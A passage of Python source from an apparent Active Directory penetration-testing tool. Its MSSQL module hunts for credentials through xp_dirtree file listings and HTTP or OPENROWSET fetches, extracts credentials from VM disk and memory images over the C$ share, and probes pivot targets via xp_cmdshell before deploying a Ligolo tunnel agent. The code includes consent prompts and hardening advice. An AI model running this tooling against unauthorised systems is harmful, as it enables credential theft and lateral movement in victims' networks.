            "Running deterministic MSSQL analysis "
            f"({mark_sensitive(phase_label, 'text')}) on "
            f"{mark_sensitive(host, 'hostname')}."
        )
        from adscan_internal.services.windows_loot_cache_service import (
            decide_loot_cache_reuse,
            make_cached_loot_fetcher,
            write_loot_cache_metadata,
        )

        from adscan_internal.services.share_content_retention import budget_phase_entries
        from adscan_internal.workspaces import domain_subpath

        # Reused loot was fetched under an earlier run's budget: do not re-fetch and
        # do not touch that run's recorded gap (content_state_dir stays None), but
        # still prune the reused copies to evidence.
        content_state_dir = None
        deferred_file_count = 0
        disk_budget_bytes = 0
        content_review = None
        if decide_loot_cache_reuse(
            shell,
            loot_dir=loot_dir,
            meta_path=loot_meta_path,
            phase_label=phase_label,
            transport_label="MSSQL",
        ):
            phase_fetcher = make_cached_loot_fetcher(loot_dir)
        else:
            content_state_dir = domain_subpath(
                shell._get_workspace_cwd(), shell.domains_dir, domain
            )
            _loot_meta_path = loot_meta_path
            # A credential phase reviews each file in memory and writes only what
            # it keeps: the disk budget is claimed per kept file, not up front.
            content_review = _mssql_content_review(
                phase=phase,
                loot_dir=loot_dir,
                remote_executor=remote_executor,
                auth=auth_for_fetch,
                entries=selected_entries,
            )
            if content_review is None:
                budgeted_entries, deferred_file_count, disk_budget_bytes = budget_phase_entries(
                    loot_dir, selected_entries
                )
            else:
                budgeted_entries = selected_entries

            def phase_fetcher(  # type: ignore[misc]
                _lmpath=_loot_meta_path,
                _entries=budgeted_entries,
                _review=content_review,
            ):
                result = _fetch_mssql_phase_files(
                    shell,
                    remote_executor=remote_executor,
                    auth=auth_for_fetch,
                    selected_entries=_entries,
                    loot_dir=loot_dir,
                    content_review=_review,
                )
                write_loot_cache_metadata(
                    _lmpath,
                    file_count=len(list(result.downloaded_files)),
                    host=host,
                    username=username,
                    phase=phase,
                    transport="mssql",
                )
                return result

        return (
            WindowsSensitivePhaseExecutionService()
            .execute_phase(
                shell,
                domain=domain,
                host=host,
                username=username,
                phase=phase,
                phase_label=phase_label,
                phase_root_abs=phase_root_abs,
                loot_dir=loot_dir,
                selected_entries_count=len(selected_entries),
                phase_excluded_total=0,
                fetcher=phase_fetcher,
                source_share="mssql",
                source_artifact="mssql deterministic file scan",
                transport_label="MSSQL",
                content_state_dir=content_state_dir,
                deferred_file_count=deferred_file_count,
                disk_budget_bytes=disk_budget_bytes,
                content_review=content_review,
            )
            .to_dict()
        )

    for phase in phase_sequence:
        if phase not in selected_phases:
            continue
        results.append(_run_phase(phase))

    # VM disk artifacts (.vhd/.vmdk/...) are not in any byte-phase extension set, so
    # the loop above never sees them. Discover them from the MSSQL filesystem map
    # and extract credentials offline via a native SMB sparse read (the read needs
    # SMB/445 to the host — MSSQL is the discovery transport, not the read one).
    _run_mssql_vm_disk_scan(
        shell,
        domain=domain,
        host=host,
        entries=entries,
        username=username,
        password=password,
    )

    loot_root_rel = os.path.relpath(run_root_abs, _get_workspace_dir(shell))
    print_info(
        "Deterministic MSSQL analysis completed. "
        f"Loot root: {mark_sensitive(loot_root_rel, 'path')}."
    )

    return {
        "completed": True,
        "output_path": output_path,
        "entry_count": len(entries),
        "listing_complete": listing_complete,
        "phases_run": results,
    }


def _run_mssql_vm_disk_scan(
    shell: MssqlShell,
    *,
    domain: str,
    host: str,
    entries: list[object],
    username: str,
    password: str,
) -> int:
    """Extract credentials from VM disk artifacts found in the MSSQL filesystem map.

    MSSQL (``xp_dirtree``-style mapping) is the DISCOVERY transport; the disk image
    is read over native SMB (sparse, single persistent session) — so this needs
    SMB/445 reachable to ``host``. Absolute ``C:\\`` paths from the map are
    translated to an SMB admin share. DC snapshots route through the DCSync selector,
    member-server snapshots through host-scoped local persistence. Best-effort:
    never aborts the surrounding scan.
    """
    try:
        from adscan_internal.cli.vm_artifact_credentials import (
            persist_vm_disk_credentials,
        )
        from adscan_internal.services.vm_artifact_service import (
            VMArtifactService,
            classify_vm_artifact,
            windows_path_to_admin_share,
        )

        vm_entries = [
            (entry, classify_vm_artifact(str(getattr(entry, "full_name", "") or "")))
            for entry in entries
        ]
        vm_entries = [(e, k) for (e, k) in vm_entries if k in ("disk", "memory")]
        if not vm_entries:
            return 0
        print_info(
            f"VM artifact scan: found {len(vm_entries)} VM disk/memory artifact(s) in "
            "the MSSQL filesystem map — extracting credentials offline (disk: sparse "
            "SMB read; memory: download + Volatility 3)."
        )
        service = VMArtifactService()
        stored_total = 0
        for entry, kind in vm_entries:
            full_name = str(getattr(entry, "full_name", "") or "")
            vm_share, vm_relpath = windows_path_to_admin_share(full_name)
            if kind == "memory":
                extraction = service.extract_from_smb_memory(
                    shell=shell,
                    domain=domain,
                    host=host,
                    share=vm_share or "C$",
                    source_path=vm_relpath or full_name,
                    auth_username=username,
                    auth_password=password,
                )
            else:
                size = int(getattr(entry, "length", 0) or 0)
                extraction = service.extract_from_smb_disk(
                    shell=shell,
                    domain=domain,
                    host=host,
                    share=vm_share or "C$",
                    source_path=vm_relpath or full_name,
                    size=size or None,  # None -> resolved via native aiosmb stat
                    auth_username=username,
                    auth_password=password,
                )
            persist_result = persist_vm_disk_credentials(
                shell,
                domain=domain,
                host=host,
                source_label=full_name,
                extraction=extraction,
            )
            stored_total += int(getattr(persist_result, "stored", 0) or 0)
        return stored_total
    except Exception as exc:  # noqa: BLE001 - VM disk scan must never abort the MSSQL scan
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        print_info_debug(f"MSSQL VM disk artifact scan failed (non-fatal): {exc}")
        return 0


def _run_mssql_low_privilege_file_review(
    shell: MssqlShell,
    backend: ImpacketMSSQLBackend,
    *,
    domain: str,
    host: str,
    username: str,
    password: str,
) -> dict[str, object]:
    """Low-privilege filesystem / credential-hygiene review via ``xp_dirtree``.

    Last-resort avenue when NO MSSQL command-execution surface exists (no
    local or linked ``xp_cmdshell``). ``xp_dirtree`` is, by default,
    EXECUTE-granted to the ``public`` role — every authenticated login can
    walk the SQL service account's filesystem view this way, without ever
    needing ``xp_cmdshell``. Reports one of three honest states mirroring the
    report's exploited/partial/closed doctrine (see
    ``adscan_internal.services.mssql_xp_dirtree_review_service`` for the full
    state table). Best-effort end to end: any failure degrades to a
    reported-but-non-fatal outcome so a probe/backend surprise never aborts
    the surrounding post-auth workflow.
    """
    marked_host = mark_sensitive(host, "hostname")
    try:
        from adscan_internal.services.mssql_xp_dirtree_review_service import (
            DEFAULT_WEB_SERVED_ROOTS,
            STATUS_CLOSED_BY_CONFIGURATION,
            STATUS_GRANTED_HARDENING_NOTE,
            build_candidate_http_urls,
            classify_web_retrieval_outcome,
            classify_xp_dirtree_review_outcome,
            discover_additional_iis_site_roots,
            discover_filesystem_via_xp_dirtree,
            fetch_file_via_http_get_candidates,
            parse_xp_dirtree_capability_rows,
            select_web_ports_from_open_ports,
        )

        print_operation_header(
            "MSSQL Low-Privilege Filesystem Review",
            details={"Domain": domain, "Host": host, "Username": username},
            icon="🗂️",
        )

        capability_probe = backend.probe_xp_dirtree_capability(
            domain=domain,
            username=username,
            secret=password,
            timeout=30,
        )
        if not capability_probe.success:
            print_info(
                "Could not evaluate the low-privilege directory-listing avenue on "
                f"{marked_host}."
            )
            return {"completed": False, "status": "probe_failed"}

        capability = parse_xp_dirtree_capability_rows(capability_probe.rows)

        if not capability.can_walk:
            print_success(
                "Low-privilege filesystem read via directory listing is closed by "
                f"configuration on {marked_host} (EXECUTE on the directory-listing "
                "extended procedure is revoked from this login)."
            )
            return {"completed": True, "status": STATUS_CLOSED_BY_CONFIGURATION}

        manifest = discover_filesystem_via_xp_dirtree(
            backend,
            domain=domain,
            username=username,
            secret=password,
        )
        entries: list[WindowsFileMapEntry] = list(manifest.get("entries") or [])

        outcome = classify_xp_dirtree_review_outcome(
            capability=capability, found_any_entries=bool(entries)
        )

        if outcome == STATUS_GRANTED_HARDENING_NOTE:
            print_warning(
                f"Any authenticated database login can enumerate the {marked_host} "
                "filesystem via directory listing (no files of interest surfaced in "
                "this pass). Recommend revoking EXECUTE on the directory-listing and "
                "file-existence extended procedures from the public role."
            )
            return {"completed": True, "status": outcome, "entry_count": 0}

        # outcome is the exposure state: persist the manifest and run the SAME
        # credential-hygiene analysis pipeline the exec-driven flow uses.
        # Content retrieval tries a plain HTTP GET first when the entry sits
        # under a discovered IIS web root (zero extra MSSQL permission beyond
        # the directory listing that already found it), then falls back to
        # the shared MSSQL download path (OPENROWSET(BULK ...) native-first,
        # PowerShell-stream fallback — which simply fails gracefully here
        # since there is no command-execution surface to fall back to).
        workspace_dir = _get_workspace_dir(shell)
        cache_key = WindowsFileMappingService.build_cache_key(
            host=host,
            username=username,
            root_strategy="xp_dirtree",
        )
        output_path = os.path.join(
            workspace_dir,
            shell.domains_dir,
            domain,
            "mssql",
            "sensitive",
            cache_key,
            "file_tree_map.json",
        )
        os.makedirs(os.path.dirname(output_path), exist_ok=True)
        with open(output_path, "w", encoding="utf-8") as handle:
            json.dump(
                {**manifest, "entries": [asdict(entry) for entry in entries]},
                handle,
                indent=2,
            )
        print_warning(
            f"Low-privilege filesystem-read exposure on {marked_host}: {len(entries)} "
            "file(s) reachable via directory listing without command execution. "
            "Recommend revoking EXECUTE on the directory-listing and file-existence "
            "extended procedures from the public role."
        )

        remote_executor = RemoteWindowsExecutionService(shell)
        auth = RemoteWindowsAuth(
            domain=domain, host=host, username=username, secret=password
        )

        # HTTP-GET retrieval is only sane against ACTUAL web-served roots (the
        # default wwwroot plus any additional IIS site discovered under
        # C:\inetpub) — never the Backup/Temp discovery roots, which are never
        # web-served and would be a guaranteed 404.
        web_roots: tuple[str, ...] = DEFAULT_WEB_SERVED_ROOTS + (
            discover_additional_iis_site_roots(
                backend, domain=domain, username=username, secret=password
            )
        )
        web_ports = select_web_ports_from_open_ports(
            _resolve_mssql_host_open_ports(shell, domain=domain, host=host)
        )
        web_hosts = _resolve_web_get_host_candidates(shell, domain=domain, host=host)
        # Per-remote-path HTTP-GET diagnosis, accumulated across every fetch —
        # a discovered-but-not-retrievable file must never disappear silently.
        http_get_diagnosis: list[dict[str, object]] = []

        def _read_from_web_root(remote_path: str) -> bytes | None:
            """The file's content when a web root on the host serves it; ``None`` otherwise."""
            web_urls = build_candidate_http_urls(
                hosts=web_hosts,
                web_roots=web_roots,
                full_path=remote_path,
                ports=web_ports,
            )
            if not web_urls:
                return None
            content, attempts = fetch_file_via_http_get_candidates(web_urls)
            if content is not None:
                return content
            web_outcome = classify_web_retrieval_outcome(attempts)
            if web_outcome == "found_not_retrievable":
                http_get_diagnosis.append(
                    {
                        "remote_path": remote_path,
                        "urls_tried": [attempt.url for attempt in attempts],
                        "statuses": [attempt.status for attempt in attempts],
                    }
                )
            return None

        def _low_priv_file_fetcher(remote_path: str, save_path: str) -> str:
            content = _read_from_web_root(remote_path)
            if content is not None:
                os.makedirs(os.path.dirname(save_path), exist_ok=True)
                with open(save_path, "wb") as content_handle:
                    content_handle.write(content)
                return save_path
            return _download_mssql_target(
                remote_executor=remote_executor,
                auth=auth,
                remote_path=remote_path,
                local_path=save_path,
            )

        run_root_abs = os.path.join(os.path.dirname(output_path), "phases")
        os.makedirs(run_root_abs, exist_ok=True)

        from adscan_internal.services.smb_sensitive_phase_orchestration_service import (
            select_sensitive_scan_phases,
        )

        selected_phases = select_sensitive_scan_phases(
            shell, domain=domain, transport_label="MSSQL (low-privilege)"
        )
        if not selected_phases:
            print_info(
                "No MSSQL low-privilege credential-hunt phases selected — skipping analysis."
            )
            return {
                "completed": True,
                "status": outcome,
                "output_path": output_path,
                "entry_count": len(entries),
                "phases_run": [],
            }

        phase_sequence = get_production_sensitive_scan_phase_sequence()
        results: list[dict[str, object]] = []

        def _run_phase(phase: str) -> dict[str, object]:
            phase_definition = get_sensitive_phase_definition(phase)
            phase_label = str(phase_definition.get("label", phase) or phase)
            if phase in {
                SMB_SENSITIVE_SCAN_PHASE_TEXT_CREDENTIALS,
                SMB_SENSITIVE_SCAN_PHASE_DOCUMENT_CREDENTIALS,
            }:
                phase_extensions = get_sensitive_file_extensions(
                    str(phase_definition.get("profile", ""))
                )
            else:
                phase_extensions = get_sensitive_phase_extensions(phase)
            selected_entries = WindowsFileMappingService.select_entries_by_extensions(
                entries=entries,
                extensions=phase_extensions,
            )
            phase_root_abs = os.path.join(run_root_abs, phase)
            loot_dir = os.path.join(phase_root_abs, "loot")
            os.makedirs(loot_dir, exist_ok=True)
            print_info(
                "Running low-privilege credential-hygiene review "
                f"({mark_sensitive(phase_label, 'text')}) on {marked_host}."
            )

            from adscan_internal.services.share_content_retention import (
                budget_phase_entries,
            )
            from adscan_internal.workspaces import domain_subpath

            content_state_dir = domain_subpath(
                shell._get_workspace_cwd(), shell.domains_dir, domain
            )
            content_review = _mssql_content_review(
                phase=phase,
                loot_dir=loot_dir,
                remote_executor=remote_executor,
                auth=auth,
                entries=selected_entries,
                read_first=_read_from_web_root,
            )
            deferred_file_count = 0
            disk_budget_bytes = 0
            if content_review is None:
                budgeted_entries, deferred_file_count, disk_budget_bytes = budget_phase_entries(
                    loot_dir, selected_entries
                )
            else:
                budgeted_entries = selected_entries

            def phase_fetcher() -> WindowsArtifactAcquisitionResult:
                file_targets = [
                    (
                        entry.full_name,
                        WindowsFileMappingService.build_local_relative_path(
                            entry.full_name
                        ),
                    )
                    for entry in budgeted_entries
                    if entry.full_name
                ]
                return WindowsArtifactAcquisitionService().acquire_files(
                    file_targets=file_targets,
                    download_dir=loot_dir,
                    environment=policy_settings.policy_environment(shell),
                    file_fetcher=_low_priv_file_fetcher,
                    content_review=content_review,
                )

            return (
                WindowsSensitivePhaseExecutionService()
                .execute_phase(
                    shell,
                    domain=domain,
                    host=host,
                    username=username,
                    phase=phase,
                    phase_label=phase_label,
                    phase_root_abs=phase_root_abs,
                    loot_dir=loot_dir,
                    selected_entries_count=len(selected_entries),
                    phase_excluded_total=0,
                    fetcher=phase_fetcher,
                    source_share="mssql",
                    source_artifact="mssql low-privilege directory listing",
                    transport_label="MSSQL (low-privilege)",
                    content_state_dir=content_state_dir,
                    deferred_file_count=deferred_file_count,
                    disk_budget_bytes=disk_budget_bytes,
                    content_review=content_review,
                )
                .to_dict()
            )

        for phase in phase_sequence:
            if phase not in selected_phases:
                continue
            results.append(_run_phase(phase))

        if http_get_diagnosis:
            print_warning(
                f"{len(http_get_diagnosis)} discovered file(s) on {marked_host} sit "
                "under a web-served root but were NOT retrievable over HTTP (auth "
                "required, a different URL, or not actually served at that path) — "
                "review them manually: "
                + ", ".join(
                    mark_sensitive(str(item["remote_path"]), "path")
                    for item in http_get_diagnosis
                )
            )

        return {
            "completed": True,
            "status": outcome,
            "output_path": output_path,
            "entry_count": len(entries),
            "phases_run": results,
            "http_get_diagnosis": http_get_diagnosis,
        }
    except Exception as exc:  # noqa: BLE001 - last-resort review must never abort the workflow
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        print_info_debug(
            f"[mssql] low-privilege filesystem review raised on {marked_host}: {exc}"
        )
        return {"completed": False, "status": "review_failed"}


def _resolve_mssql_host_open_ports(
    shell: MssqlShell, *, domain: str, host: str
) -> tuple[int, ...]:
    """Best-effort read of ``host``'s KNOWN open ports from the persisted
    current-vantage reachability report (the same inventory the pivot
    reachability checks use).

    Returns an empty tuple when the report is unavailable or the host is
    unmatched — the caller (:func:`select_web_ports_from_open_ports`) then
    falls back to the plain 80/443 default rather than guessing at scale.
    """
    try:
        from adscan_internal.services.current_vantage_reachability_service import (
            resolve_targets_from_current_vantage,
        )

        resolution = resolve_targets_from_current_vantage(
            _get_workspace_dir(shell),
            shell.domains_dir,
            domain,
            targets=[host],
        )
        for assessment in resolution.assessments:
            if assessment.matched:
                return assessment.open_ports
        return ()
    except Exception as exc:  # noqa: BLE001 - best-effort, never blocks the review
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        return ()


def _resolve_web_get_host_candidates(
    shell: MssqlShell, *, domain: str, host: str
) -> list[str]:
    """Return the HTTP-GET ``Host`` candidates to try for one MSSQL target: the
    raw IP/hostname ADscan connected to, plus the domain's resolved DC FQDN
    when it differs (some IIS host-header bindings require the exact FQDN to
    route to the right site). Best-effort — a resolution failure just leaves
    the single raw-host candidate.
    """
    candidates = [host]
    try:
        from adscan_internal.models.domain import resolve_dc_fqdn

        domain_data = (getattr(shell, "domains_data", None) or {}).get(domain) or {}
        dc_fqdn = resolve_dc_fqdn(domain_data, target_domain=domain)
        if dc_fqdn and dc_fqdn.strip().lower() != host.strip().lower():
            candidates.append(dc_fqdn.strip())
    except Exception as exc:  # noqa: BLE001 - best-effort, never blocks the review
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
    return candidates


def check_pivot_reachability_via_mssql(
    shell: MssqlShell,
    *,
    domain: str,
    host: str,
    username: str,
    password: str,
    execution_path: MssqlExecutionPath,
    offer_post_pivot_owned_followup: bool = True,
    consent_default_override: bool | None = None,
) -> None:
    """Check whether an MSSQL-execution host can reach IPs hidden from the original vantage.

    Args:
        consent_default_override: When given, overrides the CTF-workspace-based
            default for the probe/tunnel consent prompts below (propagated to
            :func:`orchestrate_ligolo_pivot_tunnel`). Automatic, scan-config-gated
            callers (``pivoting.enabled`` — see
            :func:`adscan_internal.services.pivot_service.is_pivoting_enabled`)
            pass ``True`` since the operator already opted into this class of
            action at scan-config level. ``None`` (the default) preserves
            the scan policy's ``scope_expansion`` setting for the manual
            interactive command.
    """
    from adscan_internal.cli.winrm import _load_workspace_network_reachability_report

    reachability_payload = _load_workspace_network_reachability_report(
        shell, domain=domain
    )
    if not reachability_payload:
        print_info_debug(
            "Skipping MSSQL pivot reachability check: no current-vantage reachability report is available."
        )
        return
    ip_entries = reachability_payload.get("ips", [])
    if not isinstance(ip_entries, list):
        print_info_debug(
            "Skipping MSSQL pivot reachability check: reachability report has no usable IP entries."
        )
        return
    candidate_entries, candidate_counts, _ = collect_pivot_reachability_candidates(
        source_domain=domain,
        payload=reachability_payload,
        domain_connectivity=getattr(shell, "domain_connectivity", {}) or {},
        domains_data=getattr(shell, "domains_data", {}) or {},
    )
    if candidate_counts["total_count"] == 0:
        print_info(
            "Skipping MSSQL pivot probing because there are no hidden current-vantage, "
            "service-hidden, or trusted-domain targets left to validate."
        )
        print_info_debug(
            "Skipping MSSQL pivot reachability check: no host-level hidden targets, "
            "service-hidden targets, or inter-domain trust targets exist."
        )
        return

    try:
        print_operation_header(
            "MSSQL Pivot Reachability Check",
            details={
                "Domain": domain,
                "Pivot Host": host,
                "Username": username,
                "Host Hidden IPs": str(candidate_counts["host_hidden_count"]),
                "Service Hidden IPs": str(candidate_counts["service_hidden_count"]),
                "Trusted-Domain Targets": str(candidate_counts["trusted_domain_count"]),
                "Protocol": execution_path.mode,
            },
            icon="🧭",
        )
        print_info(
            "Assessing whether this MSSQL execution path can reach hidden hosts, service-hidden "
            "targets, and unresolved trusted-domain controllers."
        )
        inventory_payload = _collect_mssql_network_inventory(
            shell=shell,
            domain=domain,
            host=host,
            username=username,
            password=password,
            execution_path=execution_path,
        )
        if not isinstance(inventory_payload, dict):
            print_warning(
                "MSSQL network inventory returned an unexpected payload; skipping pivot reachability check."
            )
            return
        remote_interfaces = inventory_payload.get("interfaces", [])
        remote_routes = inventory_payload.get("routes", [])
        interface_source = (
            str(inventory_payload.get("interface_source") or "").strip() or "none"
        )
        route_source = (
            str(inventory_payload.get("route_source") or "").strip() or "none"
        )
        if not isinstance(remote_interfaces, list):
            remote_interfaces = []
        if not isinstance(remote_routes, list):
            remote_routes = []
        normalized_interfaces = [
            entry for entry in remote_interfaces if isinstance(entry, dict)
        ]
        normalized_routes = [
            entry for entry in remote_routes if isinstance(entry, dict)
        ]
        print_info_debug(
            "MSSQL pivot inventory summary: "
            f"interface_source={mark_sensitive(interface_source, 'text')} "
            f"interfaces={len(normalized_interfaces)} "
            f"preview={mark_sensitive(_summarize_mssql_pivot_inventory(normalized_interfaces), 'text')} "
            f"route_source={mark_sensitive(route_source, 'text')} "
            f"routes={len(normalized_routes)} "
            f"route_preview={mark_sensitive(_summarize_mssql_pivot_inventory(normalized_routes, route_mode=True), 'text')}"
        )

        selected_targets = _select_mssql_pivot_targets(
            candidate_entries=candidate_entries,
            remote_interfaces=normalized_interfaces,
            remote_routes=normalized_routes,
        )
        if not selected_targets:
            hidden_targets = [
                str(entry.get("ip") or "").strip()
                for entry in candidate_entries
                if isinstance(entry, dict) and str(entry.get("ip") or "").strip()
            ]
            report_path = _persist_mssql_pivot_reachability_report(
                shell,
                domain=domain,
                host=host,
                payload={
                    "generated_at": datetime.now(timezone.utc).isoformat(),
                    "domain": domain,
                    "pivot_host": host,
                    "pivot_username": username,
                    "interfaces": normalized_interfaces,
                    "routes": normalized_routes,
                    "interface_source": interface_source,
                    "route_source": route_source,
                    "summary": {
                        "hidden_target_count": candidate_counts["host_hidden_count"],
                        "service_hidden_target_count": candidate_counts[
                            "service_hidden_count"
                        ],
                        "trusted_domain_target_count": candidate_counts[
                            "trusted_domain_count"
                        ],
                        "candidate_count": 0,
                        "confirmed_reachable_count": 0,
                        "same_subnet_no_response_count": 0,
                        "no_connectivity_confirmed_count": 0,
                    },
                    "skip_reason": "no_matching_subnet_or_route",
                    "hidden_targets": hidden_targets,
                    "candidate_origins": candidate_counts,
                    "targets": [],
                },
            )
            if report_path:
                print_info_debug(
                    "MSSQL pivot skip diagnostics saved to "
                    f"{mark_sensitive(report_path, 'path')}."
                )
            return

        subnet_candidates = sum(
            1
            for target in selected_targets
            if str(target.selection_reason).startswith("same_subnet:")
        )
        routed_candidates = len(selected_targets) - subnet_candidates
        trusted_domain_candidates = sum(
            1
            for target in selected_targets
            if target.origin == "trusted_domain_connectivity"
        )
        print_info(
            f"This host may be a useful pivot for {len(selected_targets)} target(s) "
            f"({candidate_counts['host_hidden_count']} hidden current-vantage, "
            f"{candidate_counts['service_hidden_count']} service-hidden, "
            f"{candidate_counts['trusted_domain_count']} trusted-domain, "
            f"{subnet_candidates} same-subnet, {routed_candidates} routed)."
        )
        print_info_debug(
            "MSSQL pivot candidate selection: "
            f"selected={len(selected_targets)} "
            f"trusted_domain={trusted_domain_candidates} "
            f"preview={mark_sensitive(', '.join(f'{target.ip}:{target.origin}:{target.selection_reason}' for target in selected_targets), 'text')}"
        )

        default_confirm = (
            consent_default_override
            if consent_default_override is not None
            else policy_settings.expands_scope_automatically(shell)
        )
        pivot_probe_prompt = (
            f"Do you want to probe {len(selected_targets)} likely pivot target(s) from "
            f"{mark_sensitive(host, 'hostname')} via MSSQL?"
        )
        # Route through the shell's confirm helper (when available) rather than
        # a raw Confirm.ask so non-interactive runs auto-resolve using the real
        # shell context, not just the module-level Confirm.ask patch.
        confirmer = getattr(shell, "_questionary_confirm", None)
        if callable(confirmer):
            proceed = bool(_prompt_events.ask_as("mssql.check_pivot_reachability_via_mssql.confirmer", confirmer)(pivot_probe_prompt, default=default_confirm))
        else:
            proceed = _prompt_events.ask_as("mssql.check_pivot_reachability_via_mssql.confirm_ask", confirm_ask)(pivot_probe_prompt, default=default_confirm)
        if not proceed:
            print_info("Skipping MSSQL pivot reachability probing by user choice.")
            return

        probe_stdout = _execute_powershell_via_mssql(
            shell=shell,
            domain=domain,
            host=host,
            username=username,
            password=password,
            execution_path=execution_path,
            script=_build_mssql_pivot_probe_script(selected_targets),
            operation_name="pivot_tcp_probe",
        )
        probe_payload = _load_mssql_json_stdout(probe_stdout)
        targets_payload = (
            probe_payload.get("targets", []) if isinstance(probe_payload, dict) else []
        )
        if not isinstance(targets_payload, list):
            print_warning(
                "MSSQL pivot probe returned an unexpected payload; skipping report rendering."
            )
            return

        confirmed_reachable: list[dict[str, Any]] = []
        same_subnet_no_response: list[dict[str, Any]] = []
        no_connectivity_confirmed: list[dict[str, Any]] = []
        for entry in targets_payload:
            if not isinstance(entry, dict):
                continue
            reachable_ports = [
                int(port)
                for port in entry.get("reachable_ports", [])
                if str(port).isdigit()
            ]
            reason = str(entry.get("selection_reason") or "").strip()
            if reachable_ports:
                confirmed_reachable.append(entry)
            elif reason.startswith("same_subnet:"):
                same_subnet_no_response.append(entry)
            else:
                no_connectivity_confirmed.append(entry)

        summary_payload: dict[str, Any] = {
            "generated_at": datetime.now(timezone.utc).isoformat(),
            "domain": domain,
            "pivot_host": host,
            "pivot_username": username,
            "interfaces": remote_interfaces,
            "routes": remote_routes,
            "interface_source": interface_source,
            "route_source": route_source,
            "summary": {
                "candidate_count": len(selected_targets),
                "confirmed_reachable_count": len(confirmed_reachable),
                "service_hidden_target_count": candidate_counts["service_hidden_count"],
                "trusted_domain_target_count": candidate_counts["trusted_domain_count"],
                "same_subnet_no_response_count": len(same_subnet_no_response),
                "no_connectivity_confirmed_count": len(no_connectivity_confirmed),
            },
            "candidate_origins": candidate_counts,
            "targets": targets_payload,
        }
        report_path = _persist_mssql_pivot_reachability_report(
            shell,
            domain=domain,
            host=host,
            payload=summary_payload,
        )

        if confirmed_reachable:
            print_success(
                f"{len(confirmed_reachable)} pivot target(s) appear reachable from {mark_sensitive(host, 'hostname')}."
            )
            if getattr(shell, "console", None):
                table = Table(title="Confirmed Pivot Reachability", box=None)
                table.add_column("IP")
                table.add_column("Hostname(s)")
                table.add_column("Reachable Ports")
                table.add_column("Reason")
                for entry in confirmed_reachable[:10]:
                    table.add_row(
                        mark_sensitive(str(entry.get("ip") or ""), "ip"),
                        ", ".join(
                            mark_sensitive(str(item), "hostname")
                            for item in entry.get("hostname_candidates", [])
                        )
                        or "-",
                        ", ".join(
                            str(port) for port in entry.get("reachable_ports", [])
                        )
                        or "-",
                        mark_sensitive(
                            str(entry.get("selection_reason") or ""), "text"
                        ),
                    )
                shell.console.print(table)
        if same_subnet_no_response:
            print_info(
                f"{len(same_subnet_no_response)} target(s) are on-link from the pivot host but still gave no TCP response; they may simply be down/offline."
            )
        if no_connectivity_confirmed:
            print_warning(
                f"{len(no_connectivity_confirmed)} routed target(s) still showed no confirmed TCP reachability from the pivot host."
            )
        if report_path:
            print_info(
                f"Detailed MSSQL pivot reachability report saved to {mark_sensitive(report_path, 'path')}."
            )

        if confirmed_reachable:
            tunnel_created = orchestrate_ligolo_pivot_tunnel(
                shell,
                domain=domain,
                pivot_host=host,
                username=username,
                password=password,
                confirmed_targets=confirmed_reachable,
                detect_remote_architecture=lambda **_kwargs: (
                    detect_mssql_windows_architecture(
                        shell=shell,
                        domain=domain,
                        host=host,
                        username=username,
                        password=password,
                        execution_path=execution_path,
                    )
                ),
                upload_agent=lambda **kwargs: mssql_upload(
                    shell=shell,
                    domain=kwargs["domain"],
                    host=kwargs["host"],
                    username=kwargs["username"],
                    password=kwargs["password"],
                    execution_path=execution_path,
                    local_path=kwargs["local_path"],
                    remote_path=kwargs["remote_path"],
                ),
                execute_remote_script=lambda **kwargs: _execute_powershell_via_mssql(
                    shell=shell,
                    domain=kwargs["domain"],
                    host=kwargs["host"],
                    username=kwargs["username"],
                    password=kwargs["password"],
                    execution_path=execution_path,
                    script=kwargs["script"],
                    operation_name=kwargs.get("operation_name"),
                ),
                remote_agent_os="windows",
                source_service="mssql",
                pivot_method="ligolo_mssql_pivot",
                consent_default_override=consent_default_override,
            )
            if tunnel_created:
                pivot_context = PivotExecutionContext(
                    domain=domain,
                    pivot_host=host,
                    pivot_method="ligolo_mssql_pivot",
                    pivot_tool="Ligolo",
                    source_service="mssql",
                )
                maybe_offer_post_pivot_trust_followup_from_targets(
                    shell,
                    context=pivot_context,
                    confirmed_targets=confirmed_reachable,
                )
                refresh_result = refresh_network_inventory_after_pivot(
                    shell,
                    context=pivot_context,
                )
                if refresh_result.refreshed:
                    render_post_pivot_reachability_delta(
                        shell,
                        context=pivot_context,
                        refresh_result=refresh_result,
                    )
                    if offer_post_pivot_owned_followup:
                        maybe_offer_post_pivot_owned_followup(
                            shell,
                            context=pivot_context,
                            refresh_result=refresh_result,
                        )
    except Exception as exc:  # noqa: BLE001
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        print_warning(
            f"MSSQL pivot reachability check failed on {mark_sensitive(host, 'hostname')}: {str(exc)}"
        )


def maybe_pivot_after_xpcmdshell_success(
    shell: MssqlShell,
    *,
    domain: str,
    host: str,
    username: str,
    password: str,
    linked_server: str | None = None,
    identity: str | None = None,
) -> None:
    """Probe for a fresh pivot opportunity after a successful xp_cmdshell RCE.

    SINGLE reusable entry point for "a successful xp_cmdshell edge should be
    checked as a possible pivot origin" — used both by the automatic
    cross-domain-unreachable-credential rescue in
    :func:`run_xpcmdshell_system_escalation_followup` and by the general
    graph-driven ``xp_cmdshell`` attack-step success hook in
    ``attack_path_execution.py``. Do not duplicate the
    :class:`MssqlExecutionPath` construction / :func:`check_pivot_reachability_via_mssql`
    call at either site — route both through this helper.

    Strict no-op gate: only runs when the operator has opted in via
    ``pivoting.enabled`` (:func:`~adscan_internal.services.pivot_service.is_pivoting_enabled`).
    That scan-config opt-in IS the consent for this automatic path, so the
    downstream probe/tunnel prompts are forced to proceed
    (``consent_default_override=True``) rather than falling back to the
    CTF-workspace heuristic ``check_pivot_reachability_via_mssql`` otherwise
    uses for the manual/interactive command.

    Dedup guard: keyed on ``(domain, host)`` — the pivot ORIGIN (the MSSQL
    instance with the live SQL execution channel), persisted on
    ``shell._mssql_pivot_probed_hosts`` for the session. A second successful
    ``xp_cmdshell`` edge reaching the SAME origin host (e.g. Part 1's
    cross-domain rescue call followed by Part 2's general graph hook on the
    same step, or two graph edges chained through the same linked-server
    instance) is a no-op re-probe/re-tunnel-setup attempt. Keyed on the origin
    HOST rather than the target subnet because re-probing the identical
    vantage point is always wasteful, whereas a different target subnet
    reached via a DIFFERENT host is a genuinely new candidacy question worth a
    fresh probe.

    Never raises — this is a best-effort follow-up hung off an
    already-succeeded attack step; a pivot failure here must never fail the
    step that unlocked it.
    """
